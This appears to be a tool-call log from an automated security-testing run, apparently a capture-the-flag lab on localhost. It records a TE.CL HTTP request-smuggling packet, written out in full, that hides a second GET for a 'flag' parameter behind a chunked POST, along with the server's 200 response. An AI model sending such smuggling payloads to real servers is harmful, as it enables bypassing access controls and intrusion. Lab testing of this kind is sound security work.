# Tool Call Report: send_http_request_packet

## Basic Info

- **Tool**: send_http_request_packet
- **Task**: 1-21
- **Identifier**: te_cl_smuggling_probe
- **Call ID**: 3Ig0OH7JI7Zc00mAtRezlYa0PWw

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
context-line: 5
https: "no"
match-request: "no"
packet: "POST /post.php?id=EternalBlue HTTP/1.1\r\nHost: 127.0.0.1:32798\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\nGET /post.php?id=flag HTTP/1.1\r\nHost: 127.0.0.1:32798\r\n\r\n"
redirect-times: 0
timeout-seconds: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] HTTP REQ [POST] http://127.0.0.1:32798/post.php?id=EternalBlue
[info] 127.0.0.1:32798 is open
[info] response body size: 7600
[info] dns cost: 134ns; connect time: 187.905µs; server time(firstByte arrival): 3.02069ms; total: 5.601807ms
[info] HTTP/1.1 200 OK
[info] save req[size:236] to /home/djx/yakit-projects/temp/req-packet-2769870064.txt
[info] save rsp[size:8247] to /home/djx/yakit-projects/temp/rsp-packet-1695028083.txt
``````````

## STDERR

(empty)
